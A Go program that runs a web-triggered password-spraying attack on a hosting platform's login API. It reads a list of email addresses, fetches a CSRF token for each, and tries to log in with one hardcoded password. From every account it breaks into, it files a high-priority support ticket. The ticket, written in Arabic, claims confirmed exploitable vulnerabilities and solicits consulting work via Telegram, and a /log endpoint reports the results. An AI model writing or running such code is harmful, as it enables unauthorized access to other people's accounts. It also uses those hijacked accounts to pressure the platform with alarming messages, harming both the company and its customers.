package main

import (
	"bufio"
	"context"
	"encoding/json"
	login "first/catchmail"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"os"
	"time"

	"github.com/gin-gonic/gin"
)

const (
	baseURL      = "https://www.sohobcom.ye"
	csrfEndpoint = baseURL + "/api/auth/csrf"
)

type CSRFResponse struct {
	CSRFToken string `json:"csrfToken"`
}

func fetchCSRFToken(client *http.Client) (string, error) {
	req, err := http.NewRequest(http.MethodGet, csrfEndpoint, nil)
	if err != nil {
		return "", err
	}
	req.Header.Set("Accept", "application/json")

	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return "", fmt.Errorf("unexpected csrf status: %d", resp.StatusCode)
	}

	for _, c := range resp.Cookies() {
		if c.Name == "client_csrf" && c.Value != "" {
			return c.Value, nil
		}
	}

	var csrfResp CSRFResponse
	if err := json.NewDecoder(resp.Body).Decode(&csrfResp); err != nil {
		return "", err
	}
	if csrfResp.CSRFToken == "" {
		return "", fmt.Errorf("empty csrfToken in response")
	}

	return csrfResp.CSRFToken, nil
}

func run() {
	file, _ := os.OpenFile("log.txt", os.O_CREATE|os.O_RDWR|os.O_APPEND, 0777)
	accounts, _ := os.OpenFile("a.txt", os.O_RDONLY, 0777)
	multiIO := io.MultiWriter(os.Stdout, file)

	log := slog.New(slog.NewTextHandler(multiIO, nil))

	client := &http.Client{
		Timeout: 20 * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	scanner := bufio.NewScanner(accounts)
	if err := scanner.Err(); err != nil {
		log.Error("request failed",
			"request", "scanner",
			"status", 400,
			"reason", err)
		return
	}
	for scanner.Scan() {
		email := scanner.Text()
		csrf, err := fetchCSRFToken(client)
		if err != nil {
			log.Error("request failed",
				"request", email,
				"status", 400,
				"reason", err)
			continue
		}
		result, err := login.Login(context.Background(), client, email, "2ZVupiH)xxcC+n3", csrf)
		if err != nil {
			log.Error("request failed",
				"request", email,
				"status", 401,
				"reason", err)
			continue
		}

		err = login.CreateTicket(context.Background(), client, payloadTackit(result.UserID), result.ResponseCookies["auth-session"].Value, csrf)
		if err != nil {
			log.Error("request failed",
				"request", email,
				"status", 402,
				"reason", err)
			continue
		}
		log.Info("request succeeded",
			"request", email,
			"status", 200,
			"reason", err)

		time.Sleep(30 * time.Second)

	}

}

func payloadTackit(clintId string) login.TicketRequest {
	return login.TicketRequest{
		ClientID: clintId,
		Subject:  "إشعار بوجود ملاحظات أمنية على منصة سُحبكم",
		Message: `مرحباً فريق سُحبكم،
تحية طيبة،
أنا مهندس برمجيات، وخلال تجربتي لمنصتكم وإجرائي بعض الاختبارات التقنية عليها، رصدت عدداً من نقاط الضعف والمشكلات الأمنية التي قد تؤثر في موثوقية المنصة واستقرارها، وقد تتيح إساءة استخدام بعض وظائف النظام.
وبما أن منصتكم تُقدَّم بوصفها خدمة استضافة محلية، فمن المهم أن تتمتع بأعلى مستويات الحماية والموثوقية؛ إذ يتوقع العملاء من هذا النوع من الخدمات حماية بياناتهم وبنيتهم التحتية، إلى جانب ضمان استمرارية الخدمة. وقد يؤدي استغلال هذه الثغرات إلى الإضرار بسمعة المنصة والتأثير في ثقة العملاء بها.
أجريت بعض الاختبارات العملية للتحقق من هذه المشكلات، وتأكدت من إمكانية استغلالها. لذلك فضّلت التواصل معكم لإحاطتكم علماً بها، حرصاً على أمن المنصة وحماية بنيتها التحتية، وتفادياً لأي استغلال قد يترتب عليه أثر أكبر مستقبلاً.
لدي خلفية تقنية في تطوير الأنظمة وBackend Development، ويسعدني التعاون مع فريقكم التقني لتوضيح طبيعة هذه المشكلات ومناقشة الحلول المناسبة لمعالجتها. كما يمكنني تقديم استشارة تقنية ومشاركة بعض الممارسات والحلول التي تساعد على الحد من هذه المخاطر مستقبلاً، بما يتناسب مع طبيعة خدمات الاستضافة المحلية ومتطلبات عملائها.
إذا كان لديكم اهتمام بمناقشة الأمر، فسيسعدني التواصل مع الشخص أو الفريق المسؤول عن الجانب التقني لديكم.
مع خالص التقدير،
للتواصل على تلجرام`,
		Priority:     "High",
		DepartmentID: "17",
		Lang:         "ar",
	}
}

func startA(ctx *gin.Context) {
	go run()
	ctx.JSON(200, gin.H{
		"mesaage": "s",
	})
}

func getLogs(ctx *gin.Context) {
	data, err := os.ReadFile("log.txt")
	if err != nil {
		ctx.JSON(500, gin.H{
			"ERR": err.Error(),
		})
		return
	}

	ctx.Data(200, "text/plain; charset=utf-8", data)
}

func main() {
	app := gin.Default()
	app.GET("/", startA)
	app.GET("/log", getLogs)
	app.Run(":8080")

}
